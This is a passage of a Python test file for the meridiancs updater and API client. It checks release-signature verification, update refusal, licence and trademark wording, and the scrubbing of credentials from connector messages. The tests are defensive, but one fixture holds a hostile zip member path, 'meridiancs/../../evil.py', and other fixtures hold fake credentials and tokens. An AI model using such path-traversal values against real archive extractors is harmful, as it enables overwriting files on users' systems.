        monkeypatch.setattr(m, "latest_release", fake("2.18.0"))
        monkeypatch.setattr(m, "_download_asset", lambda url, dest: local_download(url, dest, broken))
        r = m.check_update(force=True)
        try:
            m.apply_update(r)
            check("a package that fails --help is refused", "applied", "refused")
        except ValueError as e:
            check("a package that fails --help is refused", "refused", "refused")
            check("... naming the smoke test", "--help" in str(e), True)
        check("the working install survives a rejected package",
              m.installed_version().get("version"), "2.17.0")
        check("... intact, not half-written",
              "stub skill 2.17.0" in open(os.path.join(install, "SKILL.md"), encoding="utf-8").read(),
              True)
        check("... with no leftover backup", os.path.exists(m.INSTALL_REAL + ".previous"), False)
        check("... and no leftover staging dir",
              [d for d in os.listdir(os.path.dirname(m.INSTALL_REAL))
               if d.startswith(m.UPDATE_STAGING_PREFIX)], [])

        # A dev tree is refused by apply_update itself, not merely by cmd_selfupdate.
        with open(os.path.join(install, "CLAUDE.md"), "w") as f:
            f.write("x")
        monkeypatch.setattr(m, "latest_release", fake("2.19.0"))
        try:
            m.apply_update(dict(m.check_update(force=True), state="outdated",
                                latestVersion="2.19.0", assetUrl="https://github.com/o/r/x.zip"))
            check("apply_update refuses a working tree", "applied", "refused")
        except ValueError as e:
            check("apply_update refuses a working tree", "refused", "refused")
            check("... naming CLAUDE.md", "CLAUDE.md" in str(e), True)
        os.remove(os.path.join(install, "CLAUDE.md"))

    # --- the launch command never fails a session -----------------------------------------
    for args in (["selfupdate"], ["selfupdate", "--check"], ["selfupdate", "--apply"]):
        r = subprocess.run([sys.executable, MERIDIAN_PY] + args, capture_output=True, text=True,
                           env=dict(os.environ, MERIDIAN_UPDATE_REPO="jwood25/does-not-exist-xyz"))
        check("`%s` exits 0" % " ".join(args), r.returncode, 0)
        try:
            out = json.loads(r.stdout)
        except Exception:
            out = {}
        # This working tree is a git checkout, so every state here must be dev -- and an --apply
        # against it must report refusal rather than doing anything at all.
        check("  ... state=dev from a checkout", out.get("state"), "dev")
        if "--apply" in args:
            check("  ... and applies nothing", out.get("applied"), False)


def test_release_signing(m, monkeypatch, tmp_path):
    """Releases install only with a valid signature by a shipped key, checked before the zip is read.

    Security finding M1 (2026-09-22): the updater validated a package's structure and its stamp, but
    anyone able to create a release on the public repo could ship code that the smoke test would RUN
    on every install. Signing closes that; this test is what makes the verifier trustworthy, since it
    is hand-written crypto in a stdlib-only file. It is checked four independent ways -- RFC 8032's
    vectors, agreement with a reference implementation (`cryptography`) on random and tampered
    signatures, a fixture made by real ssh-keygen, and (where it is
    installed) a live ssh-keygen round trip in both directions.
    """
    import base64

    # --- 1. RFC 8032 section 7.1, tests 1-3 -------------------------------------------------------
    vectors = [
        ("9d61b19deffd5a60ba844af492ec2cc44449c5697b326919703bac031cae7f60",
         "d75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a", "",
         "e5564300c360ac729086e2cc806e828a84877f1eb8e5d974d873e065224901555fb8821590a33bac"
         "c61e39701cf9b46bd25bf5f0595bbe24655141438e7a100b"),
        ("4ccd089b28ff96da9db6c346ec114e0f5b8a319f35aba624da8cf6ed4fb8a6fb",
         "3d4017c3e843895a92b70aa74d1b7ebc9c982ccf2ec4968cc0cd55f12af4660c", "72",
         "92a009a9f0d4cab8720e820b5f642540a2b27b5416503f8fb3762223ebdb69da085ac1e43e15996e"
         "458f3613d0f11d8c387b2eaeb4302aeeb00d291612bb0c00"),
        ("c5aa8df43f9f837bedb7442f31dcb7b166d38535076f094b85ce3a2e0b4458f7",
         "fc51cd8e6218a1a38da47ed00230f0580816ed13ba3303ac5deb911548908025", "af82",
         "6291d657deec24024827e69c3abe01a30ce548a284743a445e3680d7db5ac3ac18ff9b538d16f290"
         "ae67f760984dc6594a7c15e9716ed28dc027beceea1ec40a"),
    ]
    for i, (sk, pk, msg, sig) in enumerate(vectors, 1):
        sk, pk, msg, sig = (bytes.fromhex(x) for x in (sk, pk, msg, sig))
        check("RFC 8032 test %d: the test signer reproduces the RFC's key and signature" % i,
              _t_sign(sk, msg), (pk, sig))
        check("RFC 8032 test %d: verifies" % i, m.ed25519_verify(pk, msg, sig), True)
        check("  ... and not with the message changed", m.ed25519_verify(pk, msg + b"\0", sig), False)
        flipped = sig[:40] + bytes([sig[40] ^ 0x80]) + sig[41:]
        check("  ... nor with one bit of S flipped", m.ed25519_verify(pk, msg, flipped), False)
        check("  ... nor under another key",
              m.ed25519_verify(bytes.fromhex(vectors[i % 3][1]), msg, sig), False)
    pk, msg, sig = (bytes.fromhex(vectors[0][j]) for j in (1, 2, 3))
    # S + L verifies under the bare group equation, so this is the malleability check doing its job.
    s_plus_l = (int.from_bytes(sig[32:], "little") + m._ED_L).to_bytes(32, "little")
    check("a non-canonical S (S + L) is refused", m.ed25519_verify(pk, msg, sig[:32] + s_plus_l), False)
    non_canon_y = (m._ED_P + 1).to_bytes(32, "little")      # y >= p: RFC 8032 5.1.3 says reject
    check("a non-canonical point encoding is refused",
          m.ed25519_verify(pk, msg, non_canon_y + sig[32:]), False)
    check("a short key is refused", m.ed25519_verify(pk[:31], msg, sig), False)
    check("a short signature is refused", m.ed25519_verify(pk, msg, sig[:63]), False)

    # --- 1b. differential: the verifier agrees with the reference on random and tampered input ----
    import random
    rng = random.Random(8032)
    disagreements = []
    for _ in range(100):
        seed, message = rng.randbytes(32), rng.randbytes(rng.randrange(200))
        public, signature = _t_sign(seed, message)
        bit = rng.randrange(8 * len(signature))
        tampered = bytearray(signature)
        tampered[bit // 8] ^= 1 << (bit % 8)
        for candidate in (signature, bytes(tampered)):
            if m.ed25519_verify(public, message, candidate) != _t_verifies(public, message, candidate):
                disagreements.append((seed.hex(), bit))
    check("ed25519_verify agrees with the reference on 100 random signatures and 100 tampered ones",
          disagreements, [])

    # --- 2. SSHSIG: the format, and every way it must refuse ---------------------------------------
    keys_a = [_t_pub_line("a")]
    body = b"package bytes \x00\x01\x02"

    def verdict(sig_text, message=body, keys=keys_a, namespace="meridiancs-release"):
        try:
            return ("ok", m.verify_release_signature(message, sig_text, keys=keys,
                                                     namespace=namespace)["comment"])
        except ValueError as e:
            return ("refused", str(e))

    check("a trusted key's signature verifies", verdict(_t_sshsig("a", body)),
          ("ok", "meridiancs-TEST-key-a"))
    check("... and a sha256 SSHSIG too", verdict(_t_sshsig("a", body, hash_alg="sha256"))[0], "ok")
    check("the module's own armor matches the independent writer",
          m.sshsig_armor(_t_pub_blob(_TEST_SEEDS["a"]),
                         _t_sign(_TEST_SEEDS["a"], m.sshsig_signed_data(body))[1]),
          _t_sshsig("a", body))
    for label, text, fragment in [
        ("a signature over another package", _t_sshsig("a", body + b"x"), "does not match"),
        ("an untrusted key", _t_sshsig("b", body), "not a release key"),
        ("another namespace (the key's other uses)", _t_sshsig("a", body, namespace="file"),
         "namespace"),
        ("an unsupported hash", _t_sshsig("a", body, hash_alg="sha384"), "unsupported hash"),
        ("an unknown SSHSIG version", _t_sshsig("a", body, version=2), "version"),
        ("a non-ed25519 signature type", _t_sshsig("a", body, sig_type=b"rsa-sha2-512"),
         "not an ssh-ed25519 signature"),
        ("a corrupted signature", _t_sshsig("a", body, tamper_sig=True), "does not match"),
        ("a file with no signature block", "hello", "no SSH signature block"),
        ("a block that is not base64", "-----BEGIN SSH SIGNATURE-----\n!!!\n-----END SSH SIGNATURE-----",
         "no valid release signature"),
    ]:
        v = verdict(text)
        check("SSHSIG refuses %s" % label, v[0], "refused")
        check("  ... saying why (%s)" % fragment, fragment in v[1], True)
    raw = base64.b64decode("".join(m._SSHSIG_BLOCK_RE.findall(_t_sshsig("a", body))[0].split()))
    trailing = ("-----BEGIN SSH SIGNATURE-----\n%s\n-----END SSH SIGNATURE-----\n"
                % base64.b64encode(raw + b"\0").decode("ascii"))
    check("SSHSIG refuses trailing data after the signature", verdict(trailing)[0], "refused")
    check("a co-signed file verifies if ANY block is by a trusted key",
          verdict(_t_sshsig("b", body) + _t_sshsig("a", body)), ("ok", "meridiancs-TEST-key-a"))
    check("... whichever order the blocks are in",
          verdict(_t_sshsig("a", body) + _t_sshsig("b", body))[0], "ok")
    check("more blocks than the cap are refused outright",
          "refusing more than" in verdict(_t_sshsig("b", body) * (m.RELEASE_SIG_MAX_BLOCKS + 1))[1], True)
    check("an empty key list verifies nothing", "trusts no release signing key" in
          verdict(_t_sshsig("a", body), keys=[])[1], True)
    check("the signed data is the namespace and a hash, never the message",
          body in m.sshsig_signed_data(body), False)

    # --- 3. a signature made by real ssh-keygen (OpenSSH 10.3, -Y sign -n meridiancs-release) ------
    fixture_pub = ("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBCVZlzrAGLgS1bRflKlN1uVp78/oUZftI21ABr9QlPr "
                   "interop-test")
    fixture_sig = ("-----BEGIN SSH SIGNATURE-----\n"
                   "U1NIU0lHAAAAAQAAADMAAAALc3NoLWVkMjU1MTkAAAAgEJVmXOsAYuBLVtF+UqU3W5Wnvz\n"
                   "+hRl+0jbUAGv1CU+sAAAASbWVyaWRpYW5jcy1yZWxlYXNlAAAAAAAAAAZzaGE1MTIAAABT\n"
                   "AAAAC3NzaC1lZDI1NTE5AAAAQFU5j8QSBWdqVMiRdmF8Ye8XTh+hPrte4/bjFe2DmR6pz+\n"
                   "r71RA+pB08gHjGvBqHqh90a5S0CPi1UOoXk9OogQc=\n"
                   "-----END SSH SIGNATURE-----\n")
    check("a real ssh-keygen signature verifies",
          verdict(fixture_sig, message=b"hello package\n", keys=[fixture_pub]),
          ("ok", "interop-test"))
    check("... and its fingerprint is the one ssh-keygen prints",
          m.parse_ssh_pubkey(fixture_pub)["fingerprint"],
          "SHA256:UfQT+wWjXlM0jgLVi6FAZ+SxUYLXVhSYomboJc1O99Q")
    check("... and not over a different message",
          verdict(fixture_sig, message=b"hello package!\n", keys=[fixture_pub])[0], "refused")

    # --- 4. live ssh-keygen, both directions, wherever it is installed -----------------------------
    exe = shutil.which("ssh-keygen")
    if exe:
        with tempfile.TemporaryDirectory() as t:
            key = os.path.join(t, "k")
            r = subprocess.run([exe, "-q", "-t", "ed25519", "-N", "", "-C", "live-interop", "-f", key],
                               capture_output=True, text=True)
            msgf = os.path.join(t, "pkg.zip")
            with open(msgf, "wb") as f:
                f.write(os.urandom(4096))
            s = subprocess.run([exe, "-Y", "sign", "-n", "meridiancs-release", "-f", key, msgf],
                               capture_output=True, text=True)
            if r.returncode == 0 and s.returncode == 0:
                with open(key + ".pub") as f:
                    pub = f.read()
                with open(msgf, "rb") as f:
                    data = f.read()
                with open(msgf + ".sig") as f:
                    check("live: ssh-keygen's signature verifies here",
                          verdict(f.read(), message=data, keys=[pub]), ("ok", "live-interop"))
                allowed = os.path.join(t, "allowed")
                with open(allowed, "w", newline="\n") as f:
                    f.write('meridiancs-release namespaces="meridiancs-release" %s' % pub)
                ours = os.path.join(t, "ours.sig")
                with open(ours, "w", newline="\n") as f:
                    f.write(_t_sshsig("a", data))
                with open(allowed, "a", newline="\n") as f:
                    f.write('meridiancs-release namespaces="meridiancs-release" %s\n' % _t_pub_line("a"))
                with open(msgf, "rb") as f:
                    v = subprocess.run([exe, "-Y", "verify", "-f", allowed, "-I", "meridiancs-release",
                                        "-n", "meridiancs-release", "-s", ours], stdin=f,
                                       capture_output=True, text=True)
                check("live: ssh-keygen -Y verify accepts a signature in this format", v.returncode, 0)
            else:
                print("      (ssh-keygen present but could not sign here: %s)"
                      % (r.stderr or s.stderr).strip()[:120])
    else:
        print("      (ssh-keygen not installed: live interop skipped; the fixture above still ran)")

    # --- 5. the SHIPPED keys: this is the gate that stops an unsigned-able build going out ---------
    shipped = []
    for line in m.RELEASE_SIGNING_KEYS:
        try:
            shipped.append(m.parse_ssh_pubkey(line))
        except ValueError:
            check("RELEASE_SIGNING_KEYS entry parses: %r" % line[:40], "malformed", "ok")
    # Pinned, because an install judges a release by the keys it ALREADY has: shipping a different
    # key without a release co-signed by this one would strand every install. Changing the pin is
    # that rotation, and it is deliberately a failing test until someone plans one.
    check("RELEASE_SIGNING_KEYS is the prod Vault Transit key, pinned",
          [k["fingerprint"] for k in shipped], [RELEASE_KEY_FINGERPRINT])
    test_keys = {_t_sign(s, b"")[0] for s in _TEST_SEEDS.values()}
    check("... and not a public test key", [k["comment"] for k in shipped if k["key"] in test_keys], [])
    src = open(MERIDIAN_PY, encoding="utf-8").read()
    check("no environment variable or config key can add a trusted key",
          [ln.strip() for ln in src.splitlines()
           if "SIGN" in ln.upper() and ("os.environ" in ln or "load_config" in ln or "CFG_PATH" in ln)],
          [])

    with monkeypatch.context() as mp:
        # --- 6. the updater: no signature asset, no update; a bad one stops before the zip is read ----
        rel_json = {"tag_name": "v2.30.0", "assets": [
            {"name": "meridiancs.v2.30.0.skill.zip", "size": 10,
             "browser_download_url": "https://github.com/o/r/releases/download/v2.30.0/meridiancs.v2.30.0.skill.zip"}]}
        def serve(doc):
            mp.setattr(m, "_gh_get", lambda url, **kw: json.dumps(doc).encode("utf-8"))
        serve(rel_json)
        try:
            m.latest_release("o/r")
            check("a release with no signature asset is refused", "accepted", "refused")
        except ValueError as e:
            check("a release with no signature asset is refused", "no meridiancs.v2.30.0" in str(e), True)
        sig_asset = {"name": "meridiancs.v2.30.0.skill.zip.sig", "size": 1,
                     "browser_download_url": "https://github.com/o/r/releases/download/v2.30.0/x.sig"}
        serve(dict(rel_json, assets=rel_json["assets"] + [sig_asset, dict(sig_asset)]))
        try:
            m.latest_release("o/r")
            check("... and one with two", "accepted", "refused")
        except ValueError:
            check("... and one with two", "refused", "refused")
        serve(dict(rel_json, assets=rel_json["assets"] + [sig_asset]))
        check("exactly one signature asset is carried through",
              m.latest_release("o/r").get("sigUrl"), sig_asset["browser_download_url"])

        tmp = tempfile.mkdtemp(dir=tmp_path)
        install = _su_install(tmp, "2.26.0")
        _su_env(mp, m, install, tmp)
        mp.setenv("MERIDIAN_UPDATE_REPO", "jwood25/meridiancs-public")
        ran = []
        real_smoke = m._smoke_test
        mp.setattr(m, "_smoke_test", lambda staged: (ran.append(staged), real_smoke(staged))[1])

        def leftovers():
            return [d for d in os.listdir(os.path.dirname(m.INSTALL_REAL)) if d.startswith(".meridiancs-")]

        def attempt(pkg, version):
            mp.setattr(m, "latest_release",
                       lambda repo: {
        "version": version, "tag": "v" + version, "assetName": os.path.basename(pkg), "assetSize": 1,
        "assetUrl": "https://github.com/o/r/releases/download/v%s/p.skill.zip" % version,
        "sigUrl": "https://github.com/o/r/releases/download/v%s/p.skill.zip.sig" % version})
            mp.setattr(m, "_download_asset", _su_fetch(pkg))
            del ran[:]
            try:
                return ("applied", m.apply_update(m.check_update(force=True)))
            except ValueError as e:
                return ("refused", str(e))

        def unsigned_release(repo):
            raise ValueError("release v2.30.0 carries no meridiancs.v2.30.0.skill.zip.sig")
        mp.setattr(m, "latest_release", unsigned_release)
        check("a release with no signature reads as unknown, never outdated",
              m.check_update(force=True)["state"], "unknown")
        # A package that would FAIL the smoke test, unsigned: the refusal must name the signature,
        # which proves the signature check ran first and the code never ran at all.
        broken = _su_package(tmp, "2.27.0", entry_body="raise SystemExit(3)\n", sign=None)
        with open(broken + ".sig", "w") as f:
            f.write("not a signature")
        v = attempt(broken, "2.27.0")
        check("an unsigned package is refused", v[0], "refused")
        check("... by the signature check, before the smoke test", "signature" in v[1], True)
        check("... which never ran its code", ran, [])
        check("... and nothing was extracted or left behind", leftovers(), [])
        check("... and the install is untouched", m.installed_version().get("version"), "2.26.0")

        slip = _su_package(tmp, "2.27.1", extra={"meridiancs/../../evil.py": "x"}, sign="b")
        v = attempt(slip, "2.27.1")
        check("a package signed by an unknown key is refused",
              (v[0], "not a release key" in v[1]), ("refused", True))
        check("... before the zip parser could see its hostile member", "safe relative path" in v[1], False)

        good = _su_package(tmp, "2.27.2")
        v = attempt(good, "2.27.2")
        check("a package signed by a trusted key installs", (v[0], v[1].get("toVersion")),
              ("applied", "2.27.2"))
        check("... and says which key signed it", v[1].get("signedBy", {}).get("fingerprint"),
              m.parse_ssh_pubkey(_t_pub_line("a"))["fingerprint"])

        cosigned = _su_package(tmp, "2.27.3", sign="b")
        with open(cosigned, "rb") as f:
            data = f.read()
        with open(cosigned + ".sig", "a", newline="\n") as f:
            f.write(_t_sshsig("a", data))
        check("a co-signed package installs on the key this install knows",
              attempt(cosigned, "2.27.3")[0], "applied")

        ns = _su_package(tmp, "2.27.4")
        with open(ns, "rb") as f:
            data = f.read()
        with open(ns + ".sig", "w", newline="\n") as f:
            f.write(_t_sshsig("a", data, namespace="file"))
        check("a trusted key's signature for another purpose is refused",
              attempt(ns, "2.27.4")[0], "refused")
        with open(ns + ".sig", "w", newline="\n") as f:
            f.write(_t_sshsig("a", data) + " " * (m.UPDATE_MAX_SIG_BYTES + 1))
        v = attempt(ns, "2.27.4")
        check("an oversized signature asset is refused", "exceeds" in v[1], True)
        rel_nosig = dict(m.check_update(force=True), state="outdated", latestVersion="2.27.9", sigUrl=None,
                         assetUrl="https://github.com/o/r/x.skill.zip")
        try:
            m.apply_update(rel_nosig)
            check("apply_update refuses a result with no signature URL", "applied", "refused")
        except ValueError as e:
            check("apply_update refuses a result with no signature URL", "no signature" in str(e), True)

    _test_published_signers(m)


RELEASE_KEY_FINGERPRINT = "SHA256:azE/wO3CY8Ntkf0UGX7JeZLAgBl9u3YY61KUA/eM3vo"


def _readme_signer_keys(text):
    """The keys a README's allowed_signers block publishes, or None when it has no block."""
    start, end = text.find("<!-- allowed-signers:begin -->"), text.find("<!-- allowed-signers:end -->")
    if start < 0 or end < start:
        return None
    return sorted(line.split(" ", 2)[2].strip() for line in text[start:end].splitlines()
                  if line.startswith('meridiancs-release namespaces="meridiancs-release" '))


def _test_published_signers(m):
    """Each README's allowed_signers block publishes exactly RELEASE_SIGNING_KEYS.

    It is the only way a user can check a download independently, so a stale copy is worse than
    none: a list missing the current key makes a genuine release look forged, and one still naming
    a retired key vouches for whatever that key signs.
    """
    root = os.path.dirname(os.path.dirname(MERIDIAN_PY))
    shipped = sorted(k.strip() for k in m.RELEASE_SIGNING_KEYS)
    for name in ("README.md", "README.public.md"):
        path = os.path.join(root, name)
        if not os.path.exists(path):
            continue
        with open(path, encoding="utf-8") as f:
            text = f.read()
        check("%s publishes exactly the shipped release keys" % name, _readme_signer_keys(text), shipped)
        check("... and its verify command names the principal and namespace signatures carry",
              "-I meridiancs-release -n meridiancs-release" in text, True)


def test_licensing():
    """OFL 1.1 section 2 requires the licence text with every copy of the fonts. verify-package.py
    checks the files ship; this checks they are the real texts, not placeholders."""
    root = os.path.dirname(HERE)

    def read(rel):
        with open(os.path.join(root, *rel.split("/")), encoding="utf-8") as f:
            return f.read()

    lic = read("LICENSE")
    check("LICENSE is the Apache 2.0 text",
          "Apache License" in lic and "Version 2.0, January 2004" in lic, True)
    check("... including the terms, not just the header", "END OF TERMS AND CONDITIONS" in lic, True)
    for family in ("SpaceGrotesk", "SpaceMono"):
        ofl = read("assets/fonts/%s-OFL.txt" % family)
        check("%s ships the real OFL 1.1 text" % family,
              "SIL OPEN FONT LICENSE Version 1.1" in ofl and "PERMISSION & CONDITIONS" in ofl, True)
    fonts = sorted(f for f in os.listdir(os.path.join(root, "assets", "fonts")) if f.endswith(".ttf"))
    check("every font family has its licence text",
          sorted({f.split("-")[0] for f in fonts}), ["SpaceGrotesk", "SpaceMono"])


def test_brand_fallback(m, monkeypatch, tmp_path):
    """A build with no Cyderes brand assets must not assert the brand in text either.

    This is what makes scripts/tools/make-public.py's brand strip work by *absence* rather than by
    patching source: the public tree simply has no brand files. The trap it guards is that the
    fallbacks used to be typographic -- `_logo_svg` returned the literal word "cyderes" and the
    report footer named Cyderes unconditionally -- so an unbranded build still stamped the wordmark
    into every masthead and footer. Removing the artwork and keeping the words is the same
    trademark use, minus the artwork.
    """
    if not m._branded():
        pytest.skip("unbranded tree - this asserts the fallback FROM a branded install")
    check("this repo IS branded", m._branded(), True)
    check("... so the footer names Cyderes", "Cyderes" in m._producer_note(), True)
    check("... and the wordmark is the real SVG", m._logo_svg().strip().startswith("<svg"), True)

    (tmp_path / "fonts").mkdir()
    with monkeypatch.context() as mp:
        mp.setattr(m, "_assets_dir", lambda: str(tmp_path))
        check("no brand assets -> not branded", m._branded(), False)
        check("... wordmark renders as nothing", m._logo_svg(), "")
        note = m._producer_note()
        check("... footer drops the brand name", "Cyderes" in note, False)
        check("... and still attributes the tool", "meridiancs" in note, True)
        css = m._load_css()
        check("... stylesheet falls back, no brand colour",
              "#D4FC68" in css or "cybervolt" in css.lower(), False)
        # Meridian is the queried product: naming it is nominative, and the masthead needs it.
        check("... product slot still names Meridian", m._meridian_svg(), "Meridian")
        check("... and no font faces without the font files", m._font_face_css(), "")
    check("restored to the branded install", m._branded(), True)


def test_severity_words_are_readable(m):
    """Severity words print in their severity colour (`.s-high { color: var(--high) }`), so each
    colour is body text and needs WCAG's 4.5:1. Until v2.32.0 high and med measured 2.68:1 and
    2.64:1 on the page background, below even the 3:1 large-text floor, in every report. Measured
    against every background a severity word sits on in every theme that ships: the default always,
    and the bundled one where the tree has it. The colours live in report-base.css, which both trees
    ship, so this runs in the public tree too."""
    import re as _re
    with open(os.path.join(m._assets_dir(), "report-base.css"), encoding="utf-8") as f:
        css = f.read()
    var = dict(_re.findall(r"--([\w-]+):\s*(#[0-9A-Fa-f]{6})", css))
    themes = [("default", m.DEFAULT_THEME)]
    if m._active_theme()["source"] == "bundled":
        themes.append((m._active_theme()["name"], m._active_theme()))
    for sev in ("crit", "high", "med", "low"):
        for name, theme in themes:
            for bg in ("pageBg", "panel", "zebra"):
                check("%s readable on %s's %s" % (sev, name, bg),
                      m.contrast_ratio(var[sev], theme[bg]) >= 4.5, True)
    check("the guard can fail: the old high colour", m.contrast_ratio("#E07B39", "#F9F2ED") >= 4.5, False)


def test_trademark_notice():
    """NOTICE asserts Cyderes ownership of Meridian, and no longer hedges it.

    Counsel confirmed on 2026-08-25 that Cyderes owns the Lucidum marks outright (October 2025
    merger), so three things that used to be in this file are now affirmatively wrong rather than
    merely cautious: attributing Lucidum to "its respective owner", framing the product names as
    nominative fair use, and disclaiming affiliation with the mark owner -- which post-merger is
    Cyderes disclaiming affiliation with itself.

    Asserted rather than reviewed because this is the one file in the repo whose wording IS the
    legal position. A well-meaning edit restoring the "independent API client" disclaimer would read
    as more careful and would in fact be a statement that the mark belongs to someone else.
    """
    root = os.path.dirname(HERE)
    with open(os.path.join(root, "NOTICE"), encoding="utf-8") as f:
        notice = f.read()

    for phrase in ('"Cyderes", "Meridian" and "Lucidum"', "are trademarks of Cyderes",
                   "acquired Lucidum by merger", "sole and exclusive title",
                   "conveys no right to use"):
        check("NOTICE states %r" % phrase[:34], phrase in notice, True)
    # Apache section 6 framing must survive the rewrite: ownership is why there is something to
    # withhold, not a reason to stop withholding it.
    check("... and still withholds trademark rights",
          "does NOT" in notice and "section 6" in notice, True)
    check("... and still excludes brand assets from public builds",
          "NOT licensed for redistribution" in notice, True)
    # Two finished documents are published with their wordmarks (2026-12-17). NOTICE said brand
    # artwork was excluded from public distributions without exception, which those two made untrue,
    # so it names them. Both halves: that they are there, and that they grant nothing.
    check("... names the two documents the public repository does carry",
          "two finished Cyderes documents under docs/" in notice, True)
    check("... and says they grant no right to the marks they display",
          "grants any right to use, extract or reproduce the marks" in notice, True)

    for stale in ("respective owner", "nominative fair use", "independent API client",
                  "does not imply any"):
        check("NOTICE no longer says %r" % stale, stale in notice, False)

    # The copyright line is the legally operative statement and is not up for edit.
    check("NOTICE carries the approved copyright line", "Copyright 2026 Cyderes" in notice, True)

    # Authorship: counsel's direction on 2026-08-25 was to state the position rather than leave it
    # silent -- a "clean single-author" framing beside a history carrying Co-Authored-By trailers is
    # the inconsistency, not the trailers. So the section must EXIST, must name the tool assistance,
    # and must still not assert sole authorship. Both directions are asserted because either one
    # alone permits the failure: silence invites a reader to infer the clean-record framing, and an
    # over-claim contradicts a public git log.
    check("NOTICE has an authorship section", "AUTHORSHIP" in notice, True)
    for phrase in ("developed by Cyderes personnel", "assistance of AI", "Co-Authored-By",
                   "Copyright in the", "held by Cyderes"):
        check("... states %r" % phrase[:34], phrase in notice, True)
    check("... and denies a third-party claim rather than hiding the trailers",
          "does not" in notice and "third-party" in notice, True)
    for claim in ("single author", "no outside contributors", "sole author", "single-author"):
        check("NOTICE still makes no sole-authorship claim (%s)" % claim,
              claim.lower() in notice.lower(), False)

    # The statement has to match the repository it ships with: if the trailers were ever stripped
    # from the history, the NOTICE would describe a history that no longer exists.
    #
    # Only answerable with the history present. CI checks out at depth 1, so it is SKIPPED there and
    # says so -- not quietly passed. A check that cannot see its evidence has verified nothing, which
    # is the same rule the update checker follows when GitHub is unreachable. Giving CI a full clone
    # would make it run everywhere, at the cost of fetching 190 commits on every push for one
    # assertion; this is a pre-release and local guard instead, and worth having as one.
    depth = subprocess.run(["git", "rev-list", "--count", "HEAD"], cwd=root,
                           capture_output=True, text=True)
    commits = int((depth.stdout or "").strip() or 0)
    if commits < 50:
        print("  SKIP  history trailer check - shallow clone (%d commit(s)), nothing to read"
              % commits)
    else:
        trailers = subprocess.run(["git", "log", "--format=%b"], cwd=root,
                                  capture_output=True, text=True, errors="replace")
        n = len(re.findall(r"(?im)^co-authored-by:.*claude", trailers.stdout or ""))
        check("the history still carries the trailers the NOTICE describes", n > 0, True)


# Connector messages that echo exactly what the profile allow-list drops. The allow-list keeps
# `message` verbatim, so before scrubbing every one of these values reached the preflight output.
SCRUB_PROFILES = {"connectorProfiles": [
    {"display_name": "Microsoft Active Directory (AD)", "bridge_name": "ad_ldap", "profile_name": "Corp",
     "group": "Identity Access Management", "host": "10.20.30.40", "username": "CORP\\svc_ldap",
     "password": "gAAAAABscrubsecret",
     "proxy": {"host": "proxy.scrub.invalid", "port": 8080},
     "config": {"api_url": "https://apiuser:hunter22@api.scrub.example.com/v1", "region": "us-east-1"},
     "services_list": [
         {"service": "ad_user", "display_name": "AD User", "status": "FAIL", "activity": True,
          "message": "Login failed for user 'CORP\\svc_ldap' at 10.20.30.40 via proxy.scrub.invalid; "
                     "password=hunter22"},
         # A secret straddling the 200-char cap: truncating before scrubbing would keep half of it.
         {"service": "ad_computer", "display_name": "AD Computer", "status": "FAIL", "activity": True,
          "message": "A" * 195 + " 10.20.30.40 unreachable"}]},
    {"display_name": "Okta", "bridge_name": "okta", "profile_name": "Prod", "group": "Identity",
     "services_list": [
         # One connector's error quoting ANOTHER profile's host: every profile's values scrub every
         # message, not just its own.
         {"service": "okta_user", "display_name": "Okta User", "status": "FAIL", "activity": True,
          "message": "HTTPSConnectionPool(host='10.20.30.40', port=443): Max retries exceeded"}]},
]}
SCRUB_RUNS = {"content": [
    {"bridge_name": "okta_user", "platform": "api", "profile": "Prod", "status": "Error",
     "output_records": 10, "_utc": "2026-09-20T10:00:00.000+00:00", "_time": 1789900000,
     "event_messages": [{"ERROR": "request to https://api.scrub.example.com failed: "
                                  "Authorization: Bearer abcdefghijklmnopqrstuvwxyz"}]},
    # A run whose `profile` is the whole embedded profile object, credentials included.
    {"bridge_name": "ad_user", "platform": "api",
     "profile": {"profile_name": "Corp", "config": {"username": "run_embedded_user"}},
     "status": "Error", "output_records": 0, "_utc": "2026-09-20T10:01:00.000+00:00",
     "_time": 1789900060,
     "event_messages": [{"ERROR": "bind as run_embedded_user rejected; token: tok_live_9f8e7d6c"}]},
]}


def test_security_hardening(m, monkeypatch, tmp_path):
    """Fixes from the 2026-09-22 security review. Every check here was run against the pre-fix
    meridian.py and failed there -- a guard written alongside its fix proves nothing otherwise."""
    import io

    # --- M3: connector messages are scrubbed of credential values ----------------------------------
    def fake_call(method, endpoint, body=None, retries=1):
        if "connector/profile" in endpoint:
            return SCRUB_PROFILES
        if "metrics/connector" in endpoint:
            return SCRUB_RUNS
        raise AssertionError("unexpected endpoint %r" % endpoint)

    monkeypatch.setattr(m, "call", fake_call)
    brief = m.summarize_connectors()
    full = m.summarize_connectors(brief=False)
    blob = json.dumps(brief) + json.dumps(full)
    for leak in ("svc_ldap", "10.20.30.40", "10.20.3", "proxy.scrub.invalid", "hunter22", "apiuser",
                 "api.scrub.example.com", "abcdefghijklmnop", "run_embedded_user", "tok_live_9f8e7d6c",
                 "gAAAAAB"):
        check("scrubbed from connector messages: %r" % leak, leak in blob, False)
    check("...replaced by a visible marker, not silently dropped", "[redacted]" in blob, True)
    check("...keeping the diagnostic text around it",
          "Login failed for user" in blob and "Max retries exceeded" in blob, True)

    # --- M2: the action token has a stdin channel too ----------------------------------------------
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp, "config.json"))
    monkeypatch.setattr(m, "STACKS_PATH", os.path.join(tmp, "stacks.json"))
    monkeypatch.setattr(m, "_CFG_CACHE", m._CFG_CACHE)

    class A:
        name, fqdn, token, action_token = "sec", "sec.example.com", "-", "-"
    monkeypatch.setattr(sys, "stdin", io.StringIO("tok-api\ntok-action\n"))
    try:
        m.cmd_stacks_add(A())
        entry = m.load_stacks()["stacks"]["sec"]
        check("--token - and --action-token - read two stdin lines, in order",
              [entry.get("api_token"), entry.get("action_token")], ["tok-api", "tok-action"])
    except SystemExit:
        check("--action-token - is accepted", False, True)

    # SKILL.md must route saving through the script. A model writing config.json itself skips the
    # 0600 write and drops entity_salt, and `--token '<token>'` puts the token in argv.
    skill = skill_with("launch.md")
    check("SKILL.md no longer tells the model to write config.json by hand",
          "On yes, write the file" in skill, False)
    check("...and saves through stacks add with the token on stdin",
          "never write `config.json` yourself" in skill and "--token -" in skill, True)
    check("...and shows no token-in-argv example", "--token '<token>'" in skill, False)

    # --- L3: output paths are checked before anything is written -----------------------------------
    work = tempfile.mkdtemp(dir=tmp_path)
